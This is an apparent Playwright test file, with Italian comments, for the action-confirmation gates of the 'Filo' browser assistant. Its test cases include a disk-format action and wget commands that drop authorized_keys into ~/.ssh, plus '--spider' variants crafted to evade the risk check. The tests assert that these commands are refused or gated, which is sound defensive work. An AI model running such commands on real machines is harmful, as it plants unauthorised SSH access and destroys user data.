// #146.2 / #530 — Le azioni di Filo: costo nel registro, risposta da SN_AUTONOMIA.
//
// Verifica il contratto: quello che non chiede parte subito; quello che chiede
// NON esegue finché l'utente non conferma dal popup; le parole del riquadro si
// digitano quando lo vuole la regola (il costo 4: spegnere
// una difesa, cancellare per sempre); le azioni NON registrate vengono
// rifiutate dal dispatch (anche se arrivano già "confermate" dal client).

import { test, expect } from './fixtures/electron.mjs';
import { CONFIRM_HOST, confirmState, confirmText, clickConfirm, fillConfirmInput, mouseClickConfirm, pointWhenConfirmAppears, aspettaConfermaPronta } from './helpers/confirm.mjs';

const NEWTAB = 'filo://newtab/';

// Esegue un'azione Filo nel main process, come farebbe la chat (handleFiloChat).
const execAction = (app, action, opts) =>
  app.evaluate((_electron, { action, opts }) =>
    globalThis.SN_EXECUTE_FILO_ACTION(action, opts), { action, opts });

const getSettings = (page) =>
  page.evaluate(async () => (await chrome.runtime.sendMessage({ type: 'get_settings' })).settings);

// Il terminale è acceso di serie (#892): le prove che lo accendono partono da spento.
const spegniTerminale = (page) =>
  page.evaluate(() => chrome.runtime.sendMessage({ type: 'update_settings', settings: { terminal: { enabled: false } } }));
// Un compito che ha letto una ricerca sul web: a Normale i costi 2 e 3 chiedono un clic (D-122: le parole solo al 4).
const DOPO_UNA_RICERCA = { contesto: [{ type: 'CERCA_WEB', query: 'x', _output: { results: [{ url: 'https://esempio.test/' }] } }] };
const COSTO_3 = 2;

test('livello 1 esegue subito, senza chiedere nulla', async ({ app, openTab }) => {
  const page = await openTab(NEWTAB);
  const r = await execAction(app, { type: 'TIMER', seconds: 60, label: 'Pasta' });
  expect(r.executed).toBe(true);
  // Il timer esiste davvero.
  const timers = await page.evaluate(async () =>
    (await chrome.runtime.sendMessage({ type: 'filo_get_timers' })).timers);
  expect(timers.some((t) => t.label === 'Pasta')).toBe(true);
});

test('accendere il terminale abbassa una difesa: non esegue senza «conferma»; la conferma esegue davvero', async ({ app, openTab }) => {
  const page = await openTab(NEWTAB);
  await spegniTerminale(page);
  const action = { type: 'IMPOSTA_PREFERENZA', chiave: 'terminale', valore: 'on' };

  // Senza conferma: l'azione NON viene eseguita, torna al client con la parola
  // da digitare e la spiegazione per il box.
  const r = await execAction(app, action, { richiesta: 'accendi il terminale' });
  expect(r.executed).toBe(false);
  expect(r.kept).toBe(true);
  expect(r.needsConfirm).toBe(3);
  expect(r.avviso).toBe('Abbassa una difesa di Filo.');
  expect(r.describe).toContain('erminale');
  // Il box dice il motivo una volta: l'avviso precede «Scrivi conferma», la spiegazione non lo ripete.
  expect(r.describe).not.toMatch(/difesa/i);
  expect((await getSettings(page)).terminal?.enabled || false).toBe(false);

  // Con la conferma dell'utente (MSG.FILO_CONFIRM_ACTION): esegue.
  const c = await page.evaluate(async (a) =>
    chrome.runtime.sendMessage({ type: 'filo_confirm_action', action: a, parole: ['accendi il terminale'] }), action);
  expect(c.executed).toBe(true);
  expect((await getSettings(page)).terminal?.enabled).toBe(true);
});

test('le azioni non registrate sono rifiutate, anche se "confermate"', async ({ app, openTab }) => {
  const page = await openTab(NEWTAB);
  const evil = { type: 'FORMATTA_DISCO', target: 'C:' };

  const r = await execAction(app, evil);
  expect(r.executed).toBe(false);
  expect(r.kept).toBe(false);

  // Il server riclassifica al momento della conferma: un client compromesso
  // non può far eseguire un'azione fuori registro.
  const c = await page.evaluate(async (a) =>
    chrome.runtime.sendMessage({ type: 'filo_confirm_action', action: a }), evil);
  expect(c.executed).toBe(false);
});

test('il bottone in chat apre il popup di conferma: Annulla non applica, OK applica', async ({ openTab }) => {
  const page = await openTab(NEWTAB);
  await spegniTerminale(page);
  const action = {
    type: 'IMPOSTA_PREFERENZA', chiave: 'terminale', valore: 'on',
    _confirm: { level: 2, text: 'Impostare: Modalità terminale → attiva' },
  };

  // Renderizza l'azione come farebbe una bolla di chat (hook di test, stesso
  // pattern di window.__filoEditorFormat nell'editor).
  await page.evaluate((a) => {
    const host = document.createElement('div');
    host.id = 'test-actions';
    document.body.appendChild(host);
    window.__filoDashActions.scriveUtente('accendi il terminale');
    window.__filoDashActions.renderActions(host, [a]);
  }, action);

  const btn = page.locator('#test-actions .dash-action-btn');
  await expect(btn).toBeVisible();

  // Annulla → nessuna modifica.
  await btn.click();
  const host = page.locator(CONFIRM_HOST);
  await expect(host).toBeVisible();
  await expect.poll(() => confirmText(page)).toContain('modalità terminale');
  await clickConfirm(page, 'cancel');
  await expect(host).toHaveCount(0);
  expect((await getSettings(page)).terminal?.enabled || false).toBe(false);

  // OK → la preferenza cambia davvero.
  await btn.click();
  await clickConfirm(page, 'ok');
  await expect.poll(async () => (await getSettings(page)).terminal?.enabled).toBe(true);
  await expect(btn).toContainText('✓');
});

test('#183: più impostazioni di livello 2 in una risposta → i popup si aprono in sequenza, nessun chip inerte da cliccare', async ({ openTab }) => {
  const page = await openTab(NEWTAB);
  await spegniTerminale(page);
  // Due impostazioni sensibili nella stessa risposta (come nel feedback #183:
  // "voglio non crei bottoni ma applichi direttamente").
  const actions = [
    {
      type: 'IMPOSTA_PREFERENZA', chiave: 'terminale', valore: 'on',
      _confirm: {
        level: 2,
        text: 'Filo vuole impostare: Modalità terminale → attiva.\n\n'
          + 'Questa impostazione decide se Filo può eseguire comandi nella shell del tuo computer.',
      },
    },
    {
      type: 'IMPOSTA_PREFERENZA', chiave: 'gestione_cookie', valore: 'privacy',
      _confirm: {
        level: 2,
        text: 'Filo vuole impostare: Gestione cookie → Privacy.\n\n'
          + 'Decide come Filo gestisce i cookie dei siti.',
      },
    },
  ];

  // Renderizza come una risposta FRESCA della chat (autoConfirm:true).
  await page.evaluate((acts) => {
    const host = document.createElement('div');
    host.id = 'test-actions-multi';
    document.body.appendChild(host);
    window.__filoDashActions.scriveUtente('accendi il terminale e metti i cookie in privacy');
    window.__filoDashActions.renderActions(host, acts, { autoConfirm: true });
  }, actions);

  const host = page.locator(CONFIRM_HOST);

  // Il PRIMO popup si apre DA SOLO (nessun click manuale) e spiega cosa fa + il rischio.
  await expect(host).toBeVisible();
  await expect.poll(() => confirmText(page)).toContain('modalità terminale');
  expect(await confirmText(page)).toContain('shell');
  await clickConfirm(page, 'ok');

  // Chiuso il primo, si apre DA SOLO il SECONDO (sequenziale: niente stacking).
  await expect.poll(() => confirmText(page)).toContain('gestione cookie');
  await clickConfirm(page, 'ok');
  await expect(host).toHaveCount(0);

  // Entrambe applicate davvero (asserisce il SUCCESSO, non l'assenza di errore).
  await expect.poll(async () => (await getSettings(page)).terminal?.enabled).toBe(true);
  await expect.poll(async () => (await getSettings(page)).security?.cookies?.mode).toBe('privacy');
});

test('livello 3: il bottone resta bloccato finché non si digitano le parole chieste, e «conferma» non basta', async ({ openTab }) => {
  const page = await openTab(NEWTAB);

  await page.evaluate(() => {
    window.__typedResult = undefined;
    window.SN_CONFIRM_UI.confirmTyped({ title: 'Eliminazione', text: 'Eliminare tutto.', word: 'elimina tutto' })
      .then((r) => { window.__typedResult = r; });
  });

  const host = page.locator(CONFIRM_HOST);
  await expect(host).toBeVisible();
  await expect.poll(async () => (await confirmState(page)).okDisabled).toBe(true);

  // Parola sbagliata → ancora bloccato.
  await fillConfirmInput(page, 'conferma');
  await expect.poll(async () => (await confirmState(page)).okDisabled).toBe(true);

  // Parole giuste → si sblocca ed esegue.
  await fillConfirmInput(page, 'elimina tutto');
  await expect.poll(async () => (await confirmState(page)).okDisabled).toBe(false);
  await clickConfirm(page, 'danger');
  await expect(host).toHaveCount(0);
  expect(await page.evaluate(() => window.__typedResult)).toBe(true);
});

// #592: col testo più alto del riquadro e la parola scritta, il bottone non
// resta muto. Invio o clic portano avanti il testo; in fondo eseguono.
test('livello 3 con un testo lungo: Invio e clic portano avanti il testo, e in fondo eseguono', async ({ openTab }) => {
  const page = await openTab(NEWTAB);
  await page.evaluate(() => {
    window.__typedResult = undefined;
    const righe = Array.from({ length: 60 }, (_, i) => `Riga ${i + 1}.`).join('\n');
    window.SN_CONFIRM_UI.confirmTyped({ title: 'Eliminazione', text: righe, word: 'elimina tutto' })
      .then((r) => { window.__typedResult = r; });
  });
  const host = page.locator(CONFIRM_HOST);
  await expect(host).toBeVisible();
  await fillConfirmInput(page, 'elimina tutto');
  expect((await confirmState(page)).okDisabled).toBe(true);

  await page.keyboard.press('Enter');
  await expect.poll(async () => (await confirmState(page)).textScrollTop).toBeGreaterThan(0);
  await expect(host).toBeVisible();

  for (let i = 0; i < 10 && await host.count(); i++) {
    await page.waitForTimeout(400);
    if (await host.count()) await mouseClickConfirm(page, 'danger');
  }
  await expect(host).toHaveCount(0);
  expect(await page.evaluate(() => window.__typedResult)).toBe(true);
});

// #479, #1313 — scaricare un file è costo 2 (un OK); farlo atterrare fra le chiavi, che lo dica il nome, la cartella o
// un `cd ~/.ssh` fatto prima (subito, senza chiedere niente), è costo 4: dopo una lettura non parte. Il popup dice DOVE
// il comando agisce: nel testo del comando la cartella non compare.
test('#479: scaricare chiede un OK, dentro le chiavi è un costo 4, e il popup dice dove', async ({ app, openTab }) => {
  const page = await openTab(NEWTAB);
  // La modalità terminale è il gate hard: senza, nessun comando arriva al livello.
  await page.evaluate(async () => chrome.runtime.sendMessage({
    type: 'filo_confirm_action',
    action: { type: 'IMPOSTA_PREFERENZA', chiave: 'terminale', valore: 'on' },
  }));

  const scarica = { type: 'ESEGUI_COMANDO', comando: 'wget http://esempio.test/authorized_keys' };

  // 1) Il download SENZA flag di output fa atterrare un file nella cartella di lavoro: costo 2, un OK anche dopo una
  //    ricerca (la mappa dei costi del terminale, #1313).
  const prima = await execAction(app, scarica, DOPO_UNA_RICERCA);
  expect(prima.executed).toBe(false);
  expect(prima.needsConfirm).toBe(COSTO_3);
  // 2) …e il popup dice in quale cartella il file andrebbe a finire: nel testo
  //    del comando quell'informazione non c'è.
  expect(prima.describe).toContain('wget http://esempio.test/authorized_keys');
  expect(prima.describe).toMatch(/Cartella di lavoro:\s*\S+/);
  expect(prima.riquadro.cartella, 'il riquadro che vede l\'utente dice la cartella').toMatch(/Nella cartella \S+/);

  // 3) Lo spostamento resta gratuito (è la primitiva di navigazione
  //    dell'assistente), ma il popup del comando successivo lo RACCONTA: la
  //    cartella scritta nella conferma segue il `cd` appena fatto.
  const cd = await execAction(app, { type: 'ESEGUI_COMANDO', comando: 'cd ..' }, DOPO_UNA_RICERCA);
  expect(cd.needsConfirm).toBeFalsy();
  const dopo = await execAction(app, scarica, DOPO_UNA_RICERCA);
  expect(dopo.needsConfirm).toBe(COSTO_3);
  const cartella = (r) => (String(r.describe).match(/Cartella di lavoro:\s*(\S+)/) || [])[1];
  expect(cartella(prima)).toBeTruthy();
  expect(cartella(dopo)).toBeTruthy();
  expect(cartella(dopo)).not.toBe(cartella(prima));

  // Fra le chiavi, con la cartella nel comando o con uno spostamento prima: costo 4, dopo una ricerca le parole (D-122).
  for (const comando of [
    'wget -P /home/utente/.ssh http://esempio.test/authorized_keys',
    'cd /home/utente/.ssh && wget http://esempio.test/authorized_keys',
  ]) {
    const r = await execAction(app, { type: 'ESEGUI_COMANDO', comando }, DOPO_UNA_RICERCA);
    expect(r.executed, comando).toBe(false);
    expect(r.needsConfirm, `${comando}: dopo una lettura un costo 4 vuole le parole`).toBe(3);
    expect(r.riquadro.letture.length, comando).toBeGreaterThan(0);
  }

  // Le altre forme di scaricare, `--spider` compreso, valgono come il download: nessuna esenzione letta dal testo.
  for (const comando of [
    'wget -c http://esempio.test/authorized_keys',
    'wget -N http://esempio.test/authorized_keys',
    // …e le forme che esibivano `--spider` per farsi esentare pur scaricando
    // davvero: dopo `--` wget legge la parola come un indirizzo, fra virgolette
    // e dentro l'URL non è nemmeno un'opzione. Nessuna esenzione, nessuna porta.
    'wget -N -- http://esempio.test/authorized_keys --spider',
    'wget "http://esempio.test/authorized_keys" " --spider "',
    'wget "http://esempio.test/authorized_keys#  --spider "',
    'wget --spider http://esempio.test/authorized_keys',
  ]) {
    const r = await execAction(app, { type: 'ESEGUI_COMANDO', comando }, DOPO_UNA_RICERCA);
    expect(r.needsConfirm, comando).toBe(COSTO_3);
  }

  // curl senza flag di output stampa a schermo: non fa atterrare niente, resta
  // alla conferma leggera (nessuna frizione aggiunta dove non serve).
  const stampa = await execAction(app, { type: 'ESEGUI_COMANDO', comando: 'curl http://esempio.test/x' }, DOPO_UNA_RICERCA);
  expect(stampa.needsConfirm).toBe(2);
});

// #592 — un riquadro che si apre da solo non prende come risposta un gesto
// partito per altro: chi scriveva continua a scrivere nel suo campo, e un clic
// arrivato mentre compare non vale come sì. Le tre forme del riquadro, una regola.
test('un riquadro che si apre mentre scrivi lascia i tasti al tuo campo: avviso e conferma da digitare', async ({ openTab }) => {
  const page = await openTab(NEWTAB);
  const campo = page.locator('#input');
  for (const apri of [
    () => { window.__esito = undefined; window.SN_CONFIRM_UI.notify({ title: 'Crediti in regalo', text: 'Ti sono stati regalati 50 crediti!', okLabel: 'Evviva!' }).then((r) => { window.__esito = r; }); },
    () => { window.__esito = undefined; window.SN_CONFIRM_UI.confirmTyped({ title: 'Eliminazione', text: 'Eliminare tutto.', word: 'elimina tutto' }).then((r) => { window.__esito = r; }); },
  ]) {
    await campo.fill('');
    await campo.click();
    await page.keyboard.type('che tempo', { delay: 20 });
    await page.evaluate(apri);
    await expect(page.locator(CONFIRM_HOST)).toBeVisible();
    await page.keyboard.type(' fa domani', { delay: 20 });
    await expect(page.locator(CONFIRM_HOST), 'il riquadro si è chiuso col tasto battuto per la chat').toBeVisible();
    expect(await page.evaluate(() => window.__esito)).toBeUndefined();
    await clickConfirm(page, (await confirmState(page)).hasInput ? 'cancel' : 'ok');
    await expect(page.locator(CONFIRM_HOST)).toHaveCount(0);
    await expect(campo).toHaveValue('che tempo fa domani');
  }
});

// L'Invio che spedisce e i tasti dati a un popup non sono «sta scrivendo»: la
// conferma da digitare che si apre subito dopo prende le sue parole nel suo campo.
test('nell’Aiuto, dopo l’invio o dopo un popup confermato da tastiera, le parole vanno nel campo del popup', async ({ openTab }) => {
  const page = await openTab(NEWTAB);
  await page.evaluate(() => window.SN_SIDEBAR.open());
  const area = page.locator('.sn-sidebar-input textarea');
  await expect(area).toBeVisible();
  const scriviConferma = async (caso) => {
    await expect.poll(async () => (await confirmState(page))?.hasInput).toBe(true);
    await page.keyboard.type('elimina memoria', { delay: 30 });
    const s = await confirmState(page);
    const chat = await area.inputValue();
    await page.keyboard.press('Escape');
    await expect(page.locator(CONFIRM_HOST)).toHaveCount(0);
    expect(chat, `${caso}: le parole sono finite nel campo dell’Aiuto`).toBe('');
    expect(s.okDisabled, `${caso}: le parole non sono arrivate al campo del popup`).toBe(false);
  };
  const domanda = { title: 'Cancellare per sempre tutta la memoria?', text: 'Eliminare tutta la memoria.', word: 'elimina memoria' };

  await area.click();
  await page.keyboard.type('cancella tutta la memoria', { delay: 20 });
  await page.keyboard.press('Enter');
  await page.waitForTimeout(500);
  await page.evaluate((d) => { window.SN_CONFIRM_UI.confirmTyped(d); }, domanda);
  await scriviConferma('dopo l’invio');

  await area.evaluate((el) => { el.value = ''; });
  await area.click();
  await page.evaluate((d) => {
    window.SN_CONFIRM_UI.confirm({ title: 'Procedere?', text: 'Procedo?' })
      .then(() => window.SN_CONFIRM_UI.confirmTyped(d));
  }, domanda);
  await expect(page.locator(CONFIRM_HOST)).toBeVisible();
  await aspettaConfermaPronta(page);
  for (const tasto of ['Tab', 'Tab', 'Enter']) {
    await page.keyboard.press(tasto);
    await page.waitForTimeout(100);
  }
  await scriviConferma('dopo un popup confermato da tastiera');
});

test('un clic arrivato mentre il riquadro compare non vale come sì; quello dato dopo sì', async ({ openTab }) => {
  const page = await openTab(NEWTAB);
  for (const [apri, bottone] of [
    [() => { window.__esito = undefined; window.SN_CONFIRM_UI.confirm({ title: 'Filo chiede conferma', text: 'Procedo?' }).then((r) => { window.__esito = r; }); }, 'ok'],
    [() => { window.__esito = undefined; window.SN_CONFIRM_UI.notify({ title: 'Crediti in regalo', text: 'Ti sono stati regalati 50 crediti!' }).then((r) => { window.__esito = r; }); }, 'ok'],
  ]) {
    const punto = pointWhenConfirmAppears(page, bottone);
    await page.evaluate(apri);
    const p = await punto;
    expect(p, 'il riquadro non è comparso').toBeTruthy();
    await page.mouse.click(p.x, p.y);
    await page.waitForTimeout(200);
    await expect(page.locator(CONFIRM_HOST), 'un clic arrivato mentre il riquadro compariva l’ha chiuso').toBeVisible();
    await aspettaConfermaPronta(page);
    await mouseClickConfirm(page, bottone);
    await expect(page.locator(CONFIRM_HOST)).toHaveCount(0);
    expect(await page.evaluate(() => window.__esito)).toBe(true);
  }
});

test('Esc annulla il popup di conferma', async ({ openTab }) => {
  const page = await openTab(NEWTAB);
  await page.evaluate(() => {
    window.__confirmResult = undefined;
    window.SN_CONFIRM_UI.confirm({ text: 'Procedo?' })
      .then((r) => { window.__confirmResult = r; });
  });
  await expect(page.locator(CONFIRM_HOST)).toBeVisible();
  await page.keyboard.press('Escape');
  await expect(page.locator(CONFIRM_HOST)).toHaveCount(0);
  expect(await page.evaluate(() => window.__confirmResult)).toBe(false);
});
